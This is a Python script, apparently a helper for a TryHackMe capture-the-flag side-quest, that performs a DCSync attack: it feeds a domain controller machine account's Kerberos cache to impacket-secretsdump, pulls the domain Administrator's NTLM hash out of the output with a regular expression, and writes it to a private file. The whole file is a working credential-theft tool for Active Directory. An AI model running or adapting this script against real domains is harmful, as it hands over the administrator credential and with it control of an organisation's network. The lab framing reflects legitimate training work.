#!/usr/bin/env python3
# Fuente y referencia: RenatoCDM - https://github.com/RenatoCDM/guias-tryhackme-ptbr-publico/blob/d4f59f33b532da70f326b6af90a19226e2f4949d/series/advent-of-cyber/advent-of-cyber-2026-sidequest/side-quest-10-the-scaling-of-mt-ransummit.md?plain=1#L4
"""DCSync one lab administrator hash using an existing DC Kerberos cache.

Store all outputs in private files. This helper never prints the hash.
"""

import argparse
import os
from pathlib import Path
import re
import subprocess


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument('--cache', required=True, type=Path,
                        help='Kerberos cache of the in-scope DC machine account')
    parser.add_argument('--dc-ip', required=True)
    parser.add_argument('--dc-name', required=True)
    parser.add_argument('--domain', required=True)
    parser.add_argument('--dc-machine-account', required=True,
                        help='machine account, including trailing $')
    parser.add_argument('--admin-user', default='Administrator')
    parser.add_argument('--output-hash-file', required=True, type=Path)
    parser.add_argument('--log-file', required=True, type=Path)
    args = parser.parse_args()
    if not args.cache.is_file():
        parser.error('Kerberos cache not found')
    if not args.dc_machine_account.endswith('$'):
        parser.error('--dc-machine-account must end in $')
    os.umask(0o077)
    args.output_hash_file.parent.mkdir(mode=0o700, parents=True, exist_ok=True)
    args.log_file.parent.mkdir(mode=0o700, parents=True, exist_ok=True)
    env = os.environ.copy()
    env['KRB5CCNAME'] = str(args.cache)
    command = [
        'impacket-secretsdump', '-k', '-no-pass',
        '-just-dc-user', args.admin_user,
        '-dc-ip', args.dc_ip, '-target-ip', args.dc_ip,
        f'{args.domain}/{args.dc_machine_account}@{args.dc_name}',
    ]
    result = subprocess.run(command, env=env, capture_output=True,
                            text=True, timeout=120)
    args.log_file.write_text(result.stdout + result.stderr)
    args.log_file.chmod(0o600)
    pattern = (rf'(?:^|\\){re.escape(args.admin_user)}:500:'
               rf'[0-9a-fA-F]{{32}}:([0-9a-fA-F]{{32}}):')
    matches = re.findall(pattern, result.stdout, re.MULTILINE)
    if not matches:
        print('DCSync: no matching hash; inspect private log', args.log_file,
              'exit', result.returncode)
        raise SystemExit(1)
    args.output_hash_file.write_text(matches[0].lower() + '\n')
    args.output_hash_file.chmod(0o600)
    print('DCSync: success; hash stored privately in', args.output_hash_file)


if __name__ == '__main__':
    main()
